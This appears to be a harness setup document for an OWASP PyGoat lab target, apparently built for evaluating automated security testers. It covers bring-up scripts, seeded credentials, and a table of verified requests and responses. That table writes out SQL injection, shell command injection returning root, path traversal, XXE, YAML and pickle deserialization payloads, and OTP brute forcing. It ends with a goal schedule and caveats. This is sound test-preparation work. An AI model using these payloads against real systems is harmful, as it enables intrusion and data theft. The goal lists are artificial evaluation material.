# TARGET: pygoat (OWASP PyGoat — Django/ORM teaching app)

Single container, no sidecar, SQLite inside the container filesystem.
Everything below was verified live on this stack, from inside the harness
network, on 2026-12-12.

| field | value |
| --- | --- |
| KEY | `pygoat` |
| NET | `pygoat-net` (created if missing; container joins with alias `target`) |
| container(s) | `pygoat` (one container, no volumes) |
| APP_PORT | `8000` (Django dev server, `--noreload`) |
| HOST_PORT | `8106` → `8000` (host-only; the agent never sees it) |
| target URL (agent view) | **`http://target:8000`** |
| image | `pygoat/pygoat:latest` (published; local digest-safe copy already present, no build) |
| RAM | cap `--memory 512m`; measured **43.6 MiB / 512 MiB (8.5 %)** idle via `docker stats --no-stream` (51.4 MiB right after the probe's traffic; `--noreload` keeps it to one process). Host Docker Desktop total is 3.746 GiB with ~2.4 GiB used by the other stacks, so this stack fits comfortably. |
| Django | 4.0.4, `DEBUG = True`, `ALLOWED_HOSTS` becomes `['*']` at runtime (django-heroku) |
| MARKER_PATH | `/login/` |
| MARKER | `<title>OWASP Pygoat</title>` |

Marker proof (the exact command from the brief, run on `pygoat-net`):

```
$ docker run --rm --network pygoat-net --entrypoint python3 appsec-collector \
    -c "import urllib.request;r=urllib.request.urlopen('http://target:8000/login/',timeout=20);print(r.status, b'<title>OWASP Pygoat</title>' in r.read()[:20000])"
200 True
```

`/login/` is a single unauthenticated GET that exercises the Django stack end to
end (URLconf → allauth/auth views → template engine → WSGI). It does not touch
the DB, so `up.sh` additionally asserts the seeded rows by authenticating twice
(operator account, then the lab's own raw-SQL login form) and by reading the
seeded company row through `/xssL1?q=facebook`.

## Files

| file | role |
| --- | --- |
| `up.sh` | idempotent bring-up: network → recreate container → readiness → block spoilers → seed → assert marker/login/seed/spoilers |
| `reset.sh` | full reset = `up.sh` (re-creating the container restores the image's own `db.sqlite3`; nothing an episode wrote survives) |
| `seed.py` | in-container seeder, piped to `python3 -` with `DJANGO_SETTINGS_MODULE=pygoat.settings` (idempotent, self-asserting) |
| `block_spoilers.py` | in-container spoiler strip (idempotent, self-asserting) |
| `probe.py` | the verification probe: every row of the table below, re-runnable |
| `_src/` | verbatim `views.py`, `apis.py`, `models.py` pulled out of the image, for reasoning about surfaces |

```
./targets/pygoat/up.sh                       # ~40 s cold, re-runnable
./targets/pygoat/reset.sh                    # same, full DB reset
docker run --rm -i --network pygoat-net --entrypoint python3 appsec-collector \
  - < targets/pygoat/probe.py                # live re-verification of every row
```

## Why the image needs a seeder at all (verified, not guessed)

`pygoat/pygoat:latest` ships `/app/pygoat/db.sqlite3`, but it is only *migrated*:

* `auth_user` = `Rupak`, `rupak` only, both with passwords we do not know and
  neither staff/superuser;
* `introduction_login`, `introduction_faang`, `introduction_info`,
  `introduction_comments`, `introduction_otp`, `introduction_tickits`,
  `introduction_sql_lab_table` are **empty**, so `/sql_lab` answered
  "User Not Found" for every input, `/xssL1` rendered nothing, `/xxe_see` raised
  `IndexError` and the OTP lab had no rows to update;
* `introduction_authlogin` = `(username=admin, name=null, password=admin, userid=1)`
  (this one is seeded in the image and is left alone);
* `django_site` id 2 = `example.com`, matching `SITE_ID=2`, so allauth pages work.

`seed.py` fills exactly those empty tables and adds the operator account. Reset
deletes the container, so the image's DB comes back and the seed is re-applied —
deterministic every time.

## Seeded credentials (all verified by logging in)

| account | password | where it authenticates | request shape |
| --- | --- | --- | --- |
| `operator` | `Pygoat-Operator-2024` | Django `/login/` (normal, **non-staff** user → `/admin/` stays closed) | `POST /login/` form-encoded: `username`, `password`, `csrfmiddlewaretoken`, `next=` (empty); CSRF token read from the form **and** the `csrftoken` cookie sent (`Referer: .../login/` required. Response `302` + `Set-Cookie: sessionid=…; HttpOnly; SameSite=Lax`) |
| `admin` | `admin` | lab login rows: `/sql_lab`, `/ba_lab`, `/a10_lab`, `/auth_lab/login` | lab forms only (`name`/`pass` fields; `/a10_lab` mixes `name`+`pass`) |
| `bee` | `bug` | `/sql_lab` (non-admin baseline), `/ba_lab` | as above |
| `jack` | `jacktheripper` | `/broken_access_lab_1`, `/broken_access_lab_2` (hardcoded in the view, not DB) | `name=jack&pass=jacktheripper` |
| `qa_probe_user` (created by `probe.py` only) | `Qa-Probe-Pass-2024` | `/login/` — proves `/register` works; ignored privileged fields | `POST /register`: `username`, `password1`, `password2`, `csrfmiddlewaretoken` |
| image leftover | unknown | `Rupak`, `rupak` — passwords unknown, never used | — |

Token/cookie field names: `csrfmiddlewaretoken` (form field) / `csrftoken`
(cookie) / `sessionid` (session cookie) / `token` (pickle cookie on
`/insec_des_lab`) / `admin` (`0`/`1` cookie on `/ba_lab` +
`/broken_access_lab_1`) / `userid` (cookie on `/auth_lab/*`) / `email` (cookie on
`/otp`).

Registration is **required only for the Django admin path** (and it does not
help: `UserCreationForm` never grants staff). Every lab page
(`/sql*`, `/xss*`, `/cmd*`, `/ba*`, `/ssrf*`, `/xxe*`, `/a9*`, `/a10*`,
`/insecure-design*`, `/otp`, `/api/ssrf`) is wrapped in
`if request.user.is_authenticated`, so the operator login is a precondition for
almost every goal; `/debug`, `/secret`, `/get_version`, `/500error`,
`/xxe_parse`, `/robots.txt`(only auth) and `/admin/*` are not.

## Verified surfaces

`METHOD path?param | status | literal snippet | role` — every row is a real
response on this stack (redirects **not** followed, so the status is the app's
own; snippets are the literal bytes with runs of whitespace collapsed to one
space and cut at ~110 chars). NEG = patched/hardened variant usable as a
negative control.

| # | request | status | literal response snippet | role |
| --- | --- | --- | --- | --- |
| 1 | `GET /login/` | 200 | `<title>OWASP Pygoat</title>` | MARKER, login form (unauth) |
| 2 | `POST /login/` (operator, csrf) | 302 | `Set-Cookie: sessionid=mhd2q83u5xyh6kqo27q8u35g5pl8atc1; expires=…; HttpOnly; Max-Age=1209600; Path=/; SameSite=Lax` | auth: session issued, no `Secure` |
| 3 | `GET /` (no session) | 302 | `Location: /login/` | home is gated |
| 4 | `GET /` (operator) | 200 | `<a class="nav-link" href='/logout/?next=/'>Logout</a>` | authenticated home |
| 5 | `POST /register` (`username`,`password1`,`password2`,`is_staff=1`,`is_superuser=1`) | 302 | *(empty body, `Location: /login/`)* | **NEG**: privileged fields ignored; user is not staff |
| 6 | `POST /register` (duplicate name) | 302 | *(empty body)* | silent failure, no validation surfaced |
| 7 | `GET /admin/` (no session) | 302 | `Location: /admin/login/?next=/admin/` | Django admin, staff enforced |
| 8 | `GET /admin/` (operator, non-staff) | 302 | `Location: /admin/login/?next=/admin/` | **NEG** (bfla): low-priv user cannot enter |
| 9 | `GET /admin/login/` | 200 | `<title>Log in \| Django site admin</title>` | Django admin login page |
| 10 | `GET /accounts/login/` | 200 | `<title>Sign In</title>` | allauth sign-in page |
| 11 | `GET /no-such-page` | 404 | `Using the URLconf defined in <code>pygoat.urls</code>, Django tried these URL` | DEBUG 404 → full route list |
| 12 | `GET /500error` (no session) | 500 | `The view introduction.views.error didn&#x27;t return an HttpResponse object` | DEBUG 500 traceback, unauthenticated |
| 13 | `GET /debug` (no session) | 200 | `INFO "GET /static/admin/css/dashboard.css HTTP/1.1" 304 0` | access-log exposure, unauthenticated |
| 14 | `GET /robots.txt` (no session) | 500 | `<title>ValueError at /robots.txt` (DEBUG page) | view returns `None` without a session |
| 15 | `GET /robots.txt` (operator) | 200 | `User-Agent: * Disallow: /500error` | data-exposure lab |
| 16 | `GET /get_version` (no session) | 200 | `Get Version</button><code>pyyaml v5.1</code>` | version banner, unauthenticated |
| 17 | `GET /secret` + `X-Host: admin.localhost:8000` | 200 | `You have the secret <pre>S3CR37K3Y</pre>` | header-trust secret, unauthenticated |
| 18 | `GET /secret` (no `X-Host`) | 200 | `Only admin.localhost:8000 can access, Your X-Host is None` | refusal branch (same page) |
| 19 | `POST /sql_lab` `name=admin&pass=' OR '1'='1` | 200 | `Logged in as: <pre>admin</pre>` | SQLi: string-concatenated raw query, auth bypass |
| 20 | `POST /sql_lab` (no `csrfmiddlewaretoken`) | 403 | `CSRF verification failed. Request aborted.` | **NEG** (csrf): Django CSRF enforced here |
| 21 | `POST /sql_lab` `name=admin&pass=wrong` | 200 | `The password you have entered doesnt match the username!` | lab baseline + echoed SQL |
| 22 | `POST /injection_sql_lab` `name=1&pass=' OR '1'='1` | 200 | `Logged in as: <pre>admin</pre>` | SQLi (2021 A3 lab, same raw concat) |
| 23 | `POST /a10_lab` `name=admin&pass=admin` | 200 | `Success! Logged in as <pre>admin</pre>` | **NEG** (sqli): ORM `filter()` → parameterized |
| 24 | `GET /xssL1?q=%3Cscript%3Ealert(1)%3C/script%3E` | 200 | `The company '<script>alert(1)</script>' You searched for is not Part of FAANG` | reflected XSS (`|safe`), session required |
| 25 | `GET /xssL?q=%3Cimg src=x onerror=alert(1)%3E` | 200 | `The company '<img src=x onerror=alert(1)>' You searched for` | same, alias route |
| 26 | `GET /xssL1?q=facebook` | 200 | `Ceo Name : <i>Mark Zuckerberg</i>` | seeded FAANG/info rows render |
| 27 | `POST /cmd_lab` `domain=127.0.0.1;id&os=linux` | 200 | `uid=0(root) gid=0(root) groups=0(root)` | OS command injection (`shell=True`), CSRF-exempt |
| 28 | `POST /ssrf_lab` `blog=/app/pygoat/.env` | 200 | `SOME_SECRET_KEYS = THIS_FILE_CONTAINS_SECRET_CREDENTIALS` | local file read (absolute path) |
| 29 | `POST /ssrf_lab` `blog=../../../app/pygoat/.env` | 200 | `SOME_SECRET_KEYS = THIS_FILE_CONTAINS_SECRET_CREDENTIALS` | same via `../` traversal |
| 30 | `POST /ssrf_lab` `blog=templates/Lab/ssrf/blogs/blog1.txt` | 200 | `Overview This category is added from the Top 10 community survey (#1). The data shows` | baseline (the intended in-app read) |
| 31 | `POST /xxe_parse` (XML with `SYSTEM "file:///app/pygoat/.env"`) | 200 | *response is the lab page; the entity value is written into `comments` id 1* | XXE, **unauthenticated**, state-changing |
| 32 | `GET /xxe_see` (after 31) | 200 | `Your comments : <pre>SOME_SECRET_KEYS = THIS_FILE_CONTAINS_SECRET_CREDENTIALS</pre>` | stored echo of the XXE read |
| 33 | `POST /a9_lab` multipart `file=probe.yml` (`key: value`) | 200 | `Here is your output: <pre>{&#x27;key&#x27;: &#x27;value&#x27;}</pre>` | YAML "converter": any file type accepted, parsed in memory |
| 34 | `POST /a9_lab` `!!python/object/apply:os.system ['echo PYGOAT_YAML_EXEC']` | 200 | `docker logs pygoat` → `PYGOAT_YAML_EXEC` | unsafe YAML load → command execution (output only in the container log) |
| 35 | `GET /insec_des_lab` (default cookie) | 200 | `Only Admins can see this page` | baseline |
| 36 | `GET /insec_des_lab` `Cookie: token=<base64 pickle of TestUser(admin=1)>` | 200 | `Welcome Admin, SECRETKEY:ADMIN123` | insecure deserialization (pickle in cookie) |
| 37 | `GET /otp?email=user@example.com` | 200 | `Your 3 Digit Verification Code:<code>577</code>` (a new random 3-digit code on every request) | one-time code returned in plaintext |
| 38 | `POST /otp` `otp=<code from 37>` + `Cookie: email=user@example.com` | 200 | `Login Successful as user : <code>user@example.com</code>` | login with a code the caller was handed |
| 39 | `POST /otp` `otp=100` + `Cookie: email=admin@pygoat.com` | 200 | `Login Successful as user : <code>admin@pygoat.com</code>` | 3-digit code, no attempt limit (`otp=998` → `Invalid OTP Please Try Again`) |
| 40 | `POST /ba_lab` `name=bee&pass=bug` + `Cookie: admin=1` | 200 | `Your Secret Key is <code>0NLY_F0R_4DM1N5</code>` | broken access control decided client-side |
| 41 | `POST /ba_lab` `name=bee&pass=bug` (no cookie) | 200 | `No Secret key for this User` | baseline |
| 42 | `POST /broken_access_lab_1` `name=jack&pass=jacktheripper` | 200 | `Logged in as user: <code>jack</code>` | 2021 BA lab (same `admin` cookie also unlocks it) |
| 43 | `POST /broken_access_lab_2` `name=jack&pass=jacktheripper` + `User-Agent: pygoat_admin` | 200 | `Your Secret Key is: <code>0NLY_F0R_4DM1N5</code>` | BA via User-Agent |
| 44 | `POST /broken_access_lab_2` (normal `User-Agent`) | 200 | `No Secret key for this User` | baseline |
| 45 | `POST /auth_lab/login` `username=admin&pass=admin` | 200 | `Login Successful` | plaintext password compare, identity in `userid` cookie |
| 46 | `POST /auth_lab/login` wrong password | 200 | `Check your credentials` | baseline |
| 47 | `POST /insecure-design_lab` `count=2` | 200 | ticket list rendered | A11 ticket logic (flaw needs 60 sold — see caveats) |
| 48 | `POST /insecure-design_lab` `count=99` | 200 | `You can have atmost 5 tickits` | bound enforced |
| 49 | `POST /api/ssrf` (no session) | 401 | `{"message": "UnAuthenticated User"}` | JSON API auth gate |
| 50 | `GET /api/ssrf` (operator) | 405 | `{"message": "method not allowed"}` | JSON API |
| 51 | `GET /login/` + `Origin: https://evil.example` | 200 | `no Access-Control-* header` | **NEG** (cors): no CORS headers at all |
| 52 | `GET /logout/` (operator) | 302 | `Location: /` | session invalidated (replaying the old `sessionid` → 302 to `/login/`) |
| 53 | `POST /password_reset/` `email=operator@example.com` | 500 | `<title>ConnectionRefusedError at /password_reset/` | email-only flow is broken here |
| 54 | `GET /Solutions/solution.md` | 404 | `Page not found at /Solutions/solution.md` | written walkthrough is **not routed** |
| 55 | `GET /.git/config` | 404 | `Page not found at /.git/config` | VCS metadata not served |
| 56 | `GET /ssrf_lab` (after `block_spoilers.py`) | 200 | *(no `class="lab code"`, no `View Code` button)* | spoiler removed, lab still functional |

Response headers seen on `/login/` (`GET`, 200):

```
Server: WSGIServer/0.2 CPython/3.10.4 | Vary: Cookie | X-Frame-Options: DENY |
X-Content-Type-Options: nosniff | Referrer-Policy: same-origin |
Set-Cookie: csrftoken=…; expires=…; Max-Age=31449600; Path=/; SameSite=Lax
```

plus `Cross-Origin-Opener-Policy: same-origin` on gated redirects. There is **no**
`Content-Security-Policy`, no `Strict-Transport-Security`, no
`Permissions-Policy`, and neither cookie carries `Secure` (`sessionid` is
`HttpOnly`, `csrftoken` is not).

## Out-of-scope shortcuts that are blocked (verified)

| shortcut | exact path | verified status | what was done |
| --- | --- | --- | --- |
| written solution walkthrough | `Solutions/solution.md` (on disk at `/app/pygoat/Solutions/solution.md`) | `GET /Solutions/solution.md` → **404**; `GET /pygoat/.env` → 404; `GET /.git/config` → 404; an *unnormalized* `GET /static/../pygoat/.env` → 500 `A server error occurred.  Please contact the administrator.` (STATIC_ROOT is empty, `runserver` only serves the app `static/` dirs) | not routed anywhere, so nothing to patch — `up.sh` asserts the 404 on every boot |
| "lab code" view with the vulnerable source + hint | `/ssrf_lab` — a `<div class="lab code">` block containing the `ssrf_lab` view source, a second block hinting "Try to find a .env file", toggled by `View Code` / `Hint` buttons | before: present; after `block_spoilers.py`: **absent** (row 56) | `block_spoilers.py` strips the two `lab code` blocks + their buttons; asserts the four blog inputs, `{{ blog }}` and the back-button survive |
| A11 in-page hint | `/insecure-design` — `<ul><code>Hint</code></ul><ul> Logout and then think.</ul>` | before: present; after: **absent** | same script, same assertion style |

Nothing else in the image leaks the labs' source over HTTP (grep of the served
templates found `lab code` only in `Lab/ssrf/ssrf_lab.html`; `Solutions/` and
`.git/` are outside the served roots). Neither blocked path appears in the goal
schedule below.

## APP_GOALS proposal

```python
# APP_GOALS proposal
("pygoat") : [
    # raw string-concatenated SQL behind a lab login form (auth precondition)
    ("sqli", "{url}/sql_lab", {}),
    ("sqli_endpoint", "{url}/injection_sql_lab", {"param": "name"}),
    # NEGATIVE CONTROL: same login-form shape, but the query goes through the ORM
    ("sqli_endpoint", "{url}/a10_lab", {"param": "name"}),
    # reflected, |safe-rendered query parameter
    ("xss_endpoint", "{url}/xssL1", {"param": "q"}),
    # shell=True around `dig <domain>`
    ("command_injection", "{url}/cmd_lab", {"param": "domain"}),
    # local file read through the "blog" parameter (absolute + ../ traversal)
    ("lfr_path_traversal", "{url}/ssrf_lab", {}),
    # XML external entity, writable by an unauthenticated caller
    ("xxe", "{url}/xxe_parse", {}),
    # unsafe YAML load on an upload; output surfaces in the container log
    ("deserialization", "{url}/a9_lab", {}),
    # pickle.loads on a client-controlled cookie
    ("deserialization", "{url}/insec_des_lab", {}),
    # 3-digit one-time code returned in the response, no attempt limit
    ("captcha_logic", "{url}/otp", {}),
    # plaintext password compare + identity carried in a cookie
    ("auth", "{url}/auth_lab/login", {}),
    # state-changing form with the CSRF middleware switched off
    ("csrf", "{url}/cmd_lab", {}),
    # NEGATIVE CONTROL: same POST-form shape, Django CSRF enforced (403)
    ("csrf", "{url}/sql_lab", {}),
    # Django admin + the lab's cookie/User-Agent role checks are found by discovery
    ("access_control_broad", "{url}", {}),
    # unauthenticated access-log page
    ("info_endpoint", "{url}/debug", {}),
]
```

16 goals, 2 negative controls (`/a10_lab` ORM-vs-raw-SQL, `/sql_lab` CSRF);
`/admin/` with `bfla_neg` is a third verified negative if a schedule needs one.

## APP_CONTEXT draft

> A Django web application that hosts a browsable catalogue of hands-on security
> exercises: a sidebar links one topic per page, each with a short description
> page and a separate interactive lab page that renders a small form or a
> read-only view, and most of those pages need a session. Authorized test
> credentials are operator / Pygoat-Operator-2024: log in with a POST to
> `/login/` carrying `username`, `password` and the `csrfmiddlewaretoken` from
> the form (send the `csrftoken` cookie and a `Referer` header with it) and keep
> the `sessionid` cookie in a jar, since every lab redirects to `/login/`
> without one; the lab forms also accept the seeded lab accounts admin / admin
> and bee / bug. The database is already seeded (those accounts, a small company
> dataset, one comment row and two one-time-code rows) — read those records
> instead of creating them, and use at most one throwaway account, created with
> a POST to `/register` (`username`, `password1`, `password2`). Nothing here is
> throttled or locked out, so repeated probes will not be blocked; the Django
> admin at `/admin/` needs an administrator account that is not provided, and
> password-reset e-mail is not delivered on this instance, so its reset flow
> cannot be completed.

## Caveats / what is broken or unreachable (all verified)

1. **DB ships empty.** Without `seed.py` most labs are dead (see the section
   above). `up.sh` seeds and asserts; a hand-started container is *not* usable.
2. **No superuser.** `auth_user` holds `Rupak`/`rupak` (passwords unknown, not
   staff); `/register` cannot create staff, so `/admin/` is a login form and
   nothing more. Treat the Django admin as out of scope, and as the bfla
   negative control.
3. **Registration is silent.** `/register` redirects to `/login/` even when the
   form is invalid or the username exists (`302`, empty body) — an agent gets no
   error text to quote.
4. **`/robots.txt` is 500 without a session** (`robots()` returns `None`), and
   the 500 is the Django DEBUG page (`ValueError at /robots.txt`).
5. **`/xss_lab` does not exist** — the XSS lab routes are `/xssL` and `/xssL1`
   (the `xss_lab.html` templates are reachable only through them). Any goal that
   assumes `/xss_lab` 404s.
6. **XXE is unauthenticated and writes.** `POST /xxe_parse` needs no session and
   overwrites `introduction_comments` id 1; `GET /xxe_see` (authenticated) then
   shows the entity content. `reset.sh` restores the seeded comment.
7. **A9 output goes to the container log, not the page.** The YAML payload's
   `os.system` output appears in `docker logs pygoat`; only the parsed value is
   rendered (`Here is your output`). Verified once (`PYGOAT_YAML_EXEC`).
8. **A11 ticket logic is gated.** `/insecure-design_lab` creates at most 5
   tickets per user and its logic flaw only fires once 60 tickets are sold, so
   the "design" finding is not reachable in a 25-40 call episode.
9. **E-mail flows are dead.** `POST /password_reset/` → 500
   `ConnectionRefusedError` (no SMTP in the stack, Django `EMAIL_BACKEND` points
   at localhost:25). Same for the OTP "admin" branch, which claims to have
   mailed a code — the code is only in the DB. Google/allauth social login needs
   an external OAuth provider: out of scope.
10. **`ALLOWED_HOSTS` is `['*']`** (django-heroku overrides the file's value at
    import time), so `Host: evil.example.com` is accepted (200). That is a real
    finding for the `headers`/host goals, not a harness artefact.
11. **`DEBUG = True`** → technical 404 (lists every URL pattern) and 500 pages
    with tracebacks. `/500error` triggers one unauthenticated.
12. **No rate limiting, lockout or WAF anywhere** (no throttle middleware, no
    captcha service): `/login/` and `/otp` (a 3-digit space) accept unlimited
    attempts — verified by repeated failures with no delay or block. Keep
    evaluation bounded anyway.
13. **Cookie tampering needs explicit headers.** The `token`/`admin`/`email`
    cookies must be sent alongside the session cookie; `probe.py` does this with
    a plain `Cookie:` header on a cookieless opener (a cookie jar overwrites it).
14. **Startup is ~6-10 s** (`runserver` imports Django + allauth). `up.sh` waits
    up to 120 s and fails loudly, dumping `docker logs`, if the app never
    answers; cold total is ~40 s including recreate + seed on this host.
